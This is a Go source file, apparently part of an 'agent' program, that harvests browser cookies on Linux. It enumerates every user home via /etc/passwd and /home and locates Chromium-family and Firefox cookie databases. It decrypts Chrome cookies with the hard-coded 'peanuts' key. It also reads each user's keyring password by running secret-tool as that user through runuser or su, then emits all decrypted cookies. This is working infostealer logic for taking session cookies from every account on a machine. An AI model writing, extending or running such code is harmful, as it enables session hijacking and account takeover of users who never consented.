//go:build linux

// language: Go, file: agent/internal/cookie/scan_linux.go
// Descoberta dos navegadores e decifra dos cookies no Linux.
//
// Chrome/Chromium no Linux cifra com AES-128-CBC e prefixo "v10" (chave
// derivada da senha "peanuts", PBKDF2-SHA1 1 iteração) ou "v11" (senha lida
// do keyring via libsecret). Firefox grava moz_cookies em texto puro.
package cookie

import (
	"bufio"
	"context"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"time"
)

type home struct {
	user string
	uid  string
	dir  string
}

type chromiumApp struct {
	name string
	rels []string // caminhos relativos ao home
	attr []string // atributos do item no keyring
}

var chromiumApps = []chromiumApp{
	{"Chrome", []string{
		".config/google-chrome",
		"snap/google-chrome/common/google-chrome",
		".var/app/com.google.Chrome/config/google-chrome",
	}, []string{"chrome"}},
	{"Chromium", []string{
		".config/chromium",
		"snap/chromium/common/chromium",
		".var/app/org.chromium.Chromium/config/chromium",
	}, []string{"chromium"}},
	{"Brave", []string{
		".config/BraveSoftware/Brave-Browser",
		"snap/brave/common/brave",
		".var/app/com.brave.Browser/config/BraveSoftware/Brave-Browser",
	}, []string{"brave"}},
	{"Edge", []string{
		".config/microsoft-edge",
		".var/app/com.microsoft.Edge/config/microsoft-edge",
	}, []string{"microsoft-edge", "Microsoft Edge"}},
	{"Vivaldi", []string{
		".config/vivaldi",
		".var/app/com.vivaldi.Vivaldi/config/vivaldi",
	}, []string{"vivaldi", "Vivaldi"}},
	{"Opera", []string{
		".config/opera",
		".config/opera-gx",
	}, []string{"opera", "Opera"}},
	{"Yandex", []string{".config/yandex-browser"}, []string{"yandex"}},
	{"Thorium", []string{".config/thorium"}, []string{"thorium"}},
}

func homes() []home {
	if v := os.Getenv("P1E_COOKIE_HOME"); v != "" {
		return []home{{user: "test", uid: "0", dir: v}}
	}
	var out []home
	seen := map[string]bool{}
	add := func(name, uid, dir string) {
		if dir == "" || seen[dir] || !dirExists(dir) {
			return
		}
		seen[dir] = true
		out = append(out, home{user: name, uid: uid, dir: dir})
	}
	if u, err := user.Current(); err == nil {
		add(u.Username, u.Uid, u.HomeDir)
	}
	if f, err := os.Open("/etc/passwd"); err == nil {
		sc := bufio.NewScanner(f)
		for sc.Scan() {
			line := sc.Text()
			if line == "" || strings.HasPrefix(line, "#") {
				continue
			}
			p := strings.Split(line, ":")
			if len(p) < 7 {
				continue
			}
			n, _ := strconv.Atoi(p[2])
			if n < 1000 && p[0] != "root" {
				continue
			}
			add(p[0], p[2], p[5])
		}
		_ = f.Close()
	}
	if entries, err := os.ReadDir("/home"); err == nil {
		for _, e := range entries {
			if e.IsDir() {
				add(e.Name(), "", filepath.Join("/home", e.Name()))
			}
		}
	}
	sort.Slice(out, func(i, j int) bool { return out[i].dir < out[j].dir })
	return out
}

type linuxDecryptor struct {
	peanuts []byte
	keyring []byte
	hasKR   bool
}

func newLinuxDecryptor(app chromiumApp, h home) *linuxDecryptor {
	d := &linuxDecryptor{peanuts: deriveKey("peanuts", "saltysalt", 1, 16)}
	if pw, ok := secretLookup(app.attr, h); ok {
		d.keyring = deriveKey(pw, "saltysalt", 1, 16)
		d.hasKR = true
	}
	return d
}

func (d *linuxDecryptor) decrypt(blob []byte) (string, error) {
	switch {
	case hasPrefix(blob, "v10"):
		if s, err := chromeCBC(blob, d.peanuts); err == nil {
			return s, nil
		}
		if d.hasKR {
			return chromeCBC(blob, d.keyring)
		}
		return "", errNoKey
	case hasPrefix(blob, "v11"):
		if !d.hasKR {
			return "", errNoKey
		}
		return chromeCBC(blob, d.keyring)
	case hasPrefix(blob, "v20"):
		return "", errAppBound
	default:
		return string(blob), nil
	}
}

// secretLookup lê a senha "Safe Storage" do keyring do usuário dono do home.
// Tenta como root (barramento do próprio usuário) e, se preciso, via runuser.
func secretLookup(attrs []string, h home) (string, bool) {
	tool, err := exec.LookPath("secret-tool")
	if err != nil {
		return "", false
	}
	bus := "unix:path=/run/user/" + h.uid + "/bus"
	runtime := "/run/user/" + h.uid
	ctx, cancel := context.WithTimeout(context.Background(), 4*time.Second)
	defer cancel()
	for _, a := range attrs {
		var cmd *exec.Cmd
		if h.uid != "" && h.uid != "0" && h.user != "" {
			if _, err := exec.LookPath("runuser"); err == nil {
				cmd = exec.CommandContext(ctx, "runuser", "-u", h.user, "--", "env",
					"DBUS_SESSION_BUS_ADDRESS="+bus, "XDG_RUNTIME_DIR="+runtime,
					tool, "lookup", "application", a)
			} else {
				line := "env DBUS_SESSION_BUS_ADDRESS=" + bus + " XDG_RUNTIME_DIR=" + runtime +
					" " + tool + " lookup application '" + strings.ReplaceAll(a, "'", "") + "'"
				cmd = exec.CommandContext(ctx, "su", "-s", "/bin/sh", h.user, "-c", line)
			}
		} else {
			cmd = exec.CommandContext(ctx, tool, "lookup", "application", a)
			cmd.Env = append(os.Environ(),
				"DBUS_SESSION_BUS_ADDRESS="+bus,
				"XDG_RUNTIME_DIR="+runtime)
		}
		out, err := cmd.Output()
		if err != nil {
			continue
		}
		if pw := strings.TrimRight(string(out), "\r\n"); pw != "" {
			return pw, true
		}
	}
	return "", false
}

func scan(stop <-chan struct{}, logf func(string, string, ...any), emit func(Cookie)) (int, int, int, error) {
	logf = safeLogf(logf)
	hs := homes()
	if len(hs) == 0 {
		return 0, 0, 0, errNoHome
	}
	names := make([]string, 0, len(hs))
	for _, h := range hs {
		names = append(names, h.dir)
	}
	logf("info", "homes: %s", strings.Join(names, ", "))

	seen := seenSet{}
	profiles, files, total := 0, 0, 0

	for _, h := range hs {
		if stopped(stop) {
			return profiles, files, total, nil
		}
		for _, app := range chromiumApps {
			var found bool
			var dec *linuxDecryptor
			for _, rel := range app.rels {
				root := filepath.Join(h.dir, rel)
				if !dirExists(root) {
					continue
				}
				found = true
				if dec == nil {
					dec = newLinuxDecryptor(app, h)
				}
				for _, prof := range chromiumProfiles(root) {
					if stopped(stop) {
						return profiles, files, total, nil
					}
					for _, db := range chromiumCookieFiles(prof) {
						if !seen.first(db) {
							continue
						}
						files++
						n, err := readChrome(db, app.name, profileName(prof), dec.decrypt, emit, logf)
						if err != nil {
							logf("aviso", "%s/%s: %v", app.name, profileName(prof), err)
							continue
						}
						if n > 0 {
							profiles++
							total += n
							logf("ok", "%s/%s: %d cookies", app.name, profileName(prof), n)
						}
					}
				}
			}
			if found && dec != nil && !dec.hasKR {
				logf("aviso", "%s: keyring indisponível em %s (só v10/peanuts)", app.name, h.dir)
			}
		}

		for _, pat := range []string{
			filepath.Join(h.dir, ".mozilla/firefox/*/cookies.sqlite"),
			filepath.Join(h.dir, ".librewolf/*/cookies.sqlite"),
			filepath.Join(h.dir, ".waterfox/*/cookies.sqlite"),
			filepath.Join(h.dir, "snap/firefox/common/.mozilla/firefox/*/cookies.sqlite"),
			filepath.Join(h.dir, ".var/app/org.mozilla.firefox/.mozilla/firefox/*/cookies.sqlite"),
		} {
			matches, _ := filepath.Glob(pat)
			for _, db := range matches {
				if !statFile(db) || !seen.first(db) {
					continue
				}
				files++
				prof := profileName(filepath.Dir(db))
				n, err := readFirefox(db, "Firefox", prof, emit)
				if err != nil {
					logf("aviso", "Firefox/%s: %v", prof, err)
					continue
				}
				if n > 0 {
					profiles++
					total += n
					logf("ok", "Firefox/%s: %d cookies", prof, n)
				}
			}
		}
	}
	return profiles, files, total, nil
}
